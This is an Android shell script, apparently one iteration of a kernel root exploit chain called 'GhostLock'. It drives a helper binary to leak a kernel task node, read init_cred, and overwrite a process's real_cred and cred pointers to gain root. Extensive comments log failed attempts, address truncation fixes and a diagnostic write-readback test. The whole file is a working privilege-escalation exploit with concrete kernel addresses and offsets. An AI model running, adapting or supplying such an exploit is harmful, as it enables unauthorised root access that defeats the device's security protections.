#!/system/bin/sh
# chain12.sh ！ GhostLock root chain v10 (device side, ONE adb shell).
#
# v10 adds THE DECISIVE DIAGNOSTIC: a comm-verifiable swap test. Four full
# chains (chain8 a1t1/a1t2, chain9 a2t1/a3t1/a3t2) reached the swap with
# everything verified (comm y7sNNN, runtime init_cred, full-width L, staged
# right=0 left=L, trigger rc=0) and getuid never flipped. Readback of a
# task cred field is structurally impossible (the erase always clobbers
# X+8), so instead: write via a swap-class erase to the COMM area (readable
# by the proven check-class gadget!) and read it back.
#   swap-test:  X = init_cred(runtime),  L = VERIFY-addr (= main+0x7D8)
#   readback:   X = VERIFY-addr,        L = boot_id slot (check class)
#   payload == credread payload  => swap-class erase WRITES (then the cred
#                                   fields would have to be wrong - absurd)
#   payload == comm-check bytes  => swap-class erase SILENTLY MISSES
#
# v9: swap BOTH cred-pointer fields of the leaked task (main+0x640 from the
# [target] "real_cred=" field AND main+0x800 from its " cred=" field, both
# full-width from the tool log). v8 wrote only +0x640 (the morning-proven
# offset) with a clean erase and yet getuid never flipped; the night note
# "+0x800 also does not work" was measured in the TRUNCATION era and is
# therefore invalid. Writing both settles which field getuid reads ！ and
# whichever it is, the daemon must come up.
#
# v8 FIX (20261128 08:40): reorder ！ sleep BEFORE the keeper. On this vendor
# kernel pthread_create threads DO NOT enter init_task.tasks (measured 2x in
# G4-ROOT-ROUTE ′2, reconfirmed 3x tonight: the comm self-check read the
# chain script own "sleep" task as the tail in a1t1/a2t1/a2t2). The leak
# therefore names the newest PROCESS: launch order sleep-then-keeper makes
# the KEEPER MAIN the tail (comm y7s<pid> passes the check; the swap targets
# its real_cred= field -> main polls getuid, flips, runs the daemon).
# The morning 4x manual successes had exactly this shape (keeper newest).
# Usage: chain12.sh <tag>   (tag = unique per attempt, e.g. a1t1)
#
# ROOT-CAUSE FIX (device owner 519b5d78, 20261128 08:10): /system/bin/sh on
# Android is mksh and its $(( )) is 32-BIT SIGNED arithmetic. Every chain
# script that computed a 64-bit kernel address on-device (node +/- delta)
# TRUNCATED it to the low 32 bits and the erase then wrote to unmapped low
# memory -> deterministic panic at the check/swap staging. Proof:
# dumps/chain6-att1/c6_a1t1.marks ！ node=0xffffffe157fed288 (full width,
# leak fine) but "swap L=0x57fed3c0" (truncated). This explains all 8
# chain5/chain6 panics tonight AND every historical scripted failure
# (auto_root/chain4 "no result" rounds); the morning 4x successes were
# manual full-width commands.
# FIX: ZERO shell arithmetic ！ every 64-bit operand is grep'd verbatim from
# the tool's own full-width log lines:
#   comm-check target  <- the keeper's "VERIFY comm: --wptr <0x...>" hint
#   swap target        <- the keeper's "[target] ... real_cred=<0x...>" line
#                         (= task+0x640, full width, exactly the swap target)
#   init_cred          <- the credread staging's own gadget payload string
# (static init_cred+slide was verified EQUAL to the runtime payload:
#  0xffffff8009e0bfb8 + slide 0xe30200000 = 0xffffff8e3a00bfb8 ！ the
#  constant was never wrong; only the shell arithmetic was.)
NS=y7sf
D=/data/local/tmp
TAG=${1:-x}
cd $D || exit 1
mark() { echo "$(date +%H:%M:%S) [$TAG] $*" >> $D/c12_$TAG.marks; sync; }

mark "chain12 start"
setprop debug.$NS.cmd -
setprop debug.$NS.meta -
setprop debug.$NS.daemon -

# 1) quiet period FIRST, keeper SECOND ！ launch order decides the leak!
#    Threads (pthread_create) do NOT enter init_task.tasks on this vendor
#    kernel, so the tail at leak time is the newest PROCESS: if the script
#    spawned anything after the keeper (like the old `sleep 55` below the
#    launch), that task displaced the keeper and the comm check read
#    "sleep\0" three times (a1t1/a2t1/a2t2, dumps/chain7-att*). With the
#    sleep forked FIRST, the keeper main (comm "y7s<pid>") is the newest
#    process -> the leak names IT -> the swap writes its task+0x640 ->
#    main polls getuid, flips and runs the daemon. This is exactly the
#    shape of the morning 4x manual successes.
sleep 55 &
SLEEPPID=$!
mark "quiet sleep forked (this task is the pre-keeper tail placeholder)"
# 1) keeper: *(boot_id .data) = &init_task.tasks.prev  ->  tasks.tail node
#    (morning-proven leak; addresses are literals, no arithmetic involved)
nohup ./g4y7s_w32 --keeper --uid0 --ns $NS --act --fork-after 1200 \
      --wptr 0xffffff8009dfc250 0xffffff8009eaa630 --log $D/c12_$TAG.keep.log \
      >/dev/null 2>&1 &
mark "keeper launched"
# the sleep from above covers the keeper staging window (~15-45 s): any task
# created between the trigger and the keeper's gadget read (120 ms) would
# displace the tail; the script forks nothing here. Wait ONLY for the sleep
# (a bare `wait` would also wait for the never-exiting keeper).
wait $SLEEPPID
node=
i=0
while [ $i -lt 15 ]; do
    node=$(grep -o 'node=0x[0-9a-f]*' c12_$TAG.keep.log 2>/dev/null | tail -1 | cut -d= -f2)
    [ -n "$node" ] && break
    sleep 3
    i=$((i + 1))
done
mark "node=$node"
[ -z "$node" ] && { echo "FAIL no-node"; exit 2; }

# 2) comm self-check (briefing countermeasure b, restored): read the tail
#    task's comm; it must decode as "y7s..." (y7sact / y7s<pid> ！ both are
#    this keeper's pollers and either being rooted starts the daemon). A
#    foreign tail (adb task, kernel thread) -> clean abort, no cred write.
#    The target address comes FULL-WIDTH from the keeper's own VERIFY hint.
VC=$(grep -o 'VERIFY comm: --wptr 0x[0-9a-f]*' c12_$TAG.keep.log | tail -1 | grep -o '0x[0-9a-f]*$')
mark "commcheck addr=$VC"
case "$VC" in
0xffffff*) ;;
*) echo "FAIL no-verify-hint $VC"; exit 7;;
esac
./g4y7s_w32 --wptr $VC 0xffffff8009eaa630 --rawx --log $D/c12_$TAG.chk.log \
      > $D/c12_$TAG.chk.out 2>&1
pay=$(grep -o 'payload=0x[0-9a-f]*' c12_$TAG.chk.out | tail -1 | cut -d= -f2)
mark "comm payload=$pay"
case "$pay" in
*733779) mark "COMM_OK";;
*) echo "FAIL comm $pay"; exit 3;;
esac

# 3) runtime init_cred read (morning-proven step 2): boot_id .data points at
#    &init_task.real_cred; the staging prints its own gadget payload
#    (stderr unbuffered). Collateral: init_task.cred(+0x648)=boot_id slot
#    (morning-tolerated).
./g4y7s_w32 --wptr 0xffffff8009dfc380 0xffffff8009eaa630 --log $D/c12_$TAG.cred.log \
      > $D/c12_$TAG.cred.out 2>&1
cred=$(grep -o 'payload=0x[0-9a-f]*' c12_$TAG.cred.out | tail -1 | cut -d= -f2)
mark "credread payload=$cred"
case "$cred" in
0xffffff*) ;;
*) echo "FAIL credread $cred"; exit 5;;
esac

# 4) swap: *(task+0x640) = <runtime init_cred>, both --raw. L is grep'd from
#    the keeper's [target] line (full width; the tool labels it real_cred ！
#    on this vendor kernel +0x640 is the cred that flips getuid, the tool's
#    own +0x800 label is wrong ！ G4-ROOT-ROUTE ′3). Collateral:
#    init_cred+8 (gid) = target (morning-proven harmless).
L=$(grep -o 'real_cred=0x[0-9a-f]*' c12_$TAG.keep.log | tail -1 | cut -d= -f2)
mark "swap L=$L X=$cred"
case "$L" in
0xffffff*) ;;
*) echo "FAIL no-L $L"; exit 6;;
esac

# 3b) THE DECISIVE DIAGNOSTIC (v10): a swap-class erase aimed at the COMM
#     area, then a check-class gadget readback of that comm.
#     If the swap-class write lands, comm[0..7] becomes the low 8 bytes of
#     the runtime init_cred pointer (identical to the credread payload).
LC=$(grep -o 'VERIFY comm: --wptr 0x[0-9a-f]*' c12_$TAG.keep.log | tail -1 | grep -o '0x[0-9a-f]*$')
mark "swtst X=$cred L=$LC"
./g4y7s_w32 --wptr $cred $LC --raw --log $D/c12_$TAG.swtst.log > $D/c12_$TAG.swtst.out 2>&1
mark "swtst fired"
./g4y7s_w32 --wptr $LC 0xffffff8009eaa630 --rawx --log $D/c12_$TAG.rb.log > $D/c12_$TAG.rb.out 2>&1
rbpay=$(grep -o 'payload=0x[0-9a-f]*' c12_$TAG.rb.out | tail -1 | cut -d= -f2)
mark "readback comm0=$rbpay (credread was $cred)"

./g4y7s_w32 --wptr $cred $L --raw --log $D/c12_$TAG.swap.log > $D/c12_$TAG.swap.out 2>&1
mark "swap1 fired (+0x640)"
KPID=$(grep -o "comm set to y7s[0-9]*" c12_$TAG.keep.log | tail -1 | grep -o "[0-9]*$")
KPID=${KPID#y7s}
mark "kpid=$KPID status-after-swap1:"
grep -E "^(Name|State|Uid|Gid|CapPrm|CapEff)" /proc/$KPID/status >> $D/c12_$TAG.marks 2>&1
sync

# 4b) second swap: the OTHER cred-pointer field (+0x800, the " cred=" field
#     of the same [target] line, full width). v8 wrote only +0x640 with a
#     clean erase and getuid never flipped; the historical "+0x800 does not
#     work" was measured with truncated addresses (invalid). Whichever
#     field getuid actually reads, one of the two writes must flip it.
#     Collateral: init_cred+8 (gid) = target ！ same benign slot as swap1.
L2=$(grep -o ' cred=0x[0-9a-f]*' c12_$TAG.keep.log | tail -1 | tr -d ' ' | cut -d= -f2)
mark "swap2 L2=$L2 X=$cred"
case "$L2" in
0xffffff*) ;;
*) echo "FAIL no-L2 $L2"; exit 8;;
esac
./g4y7s_w32 --wptr $cred $L2 --raw --log $D/c12_$TAG.swap2.log > $D/c12_$TAG.swap2.out 2>&1
mark "swap2 fired (+0x800)"
mark "status-after-swap2:"
grep -E "^(Name|State|Uid|Gid|CapPrm|CapEff)" /proc/$KPID/status >> $D/c12_$TAG.marks 2>&1
sync
sleep 6
d=$(getprop debug.$NS.daemon)
mark "daemon=$d"
[ "$d" != "i7rootd" ] && { echo "FAIL no-daemon d=$d"; exit 4; }
echo "ROOTED"
mark "ROOTED"
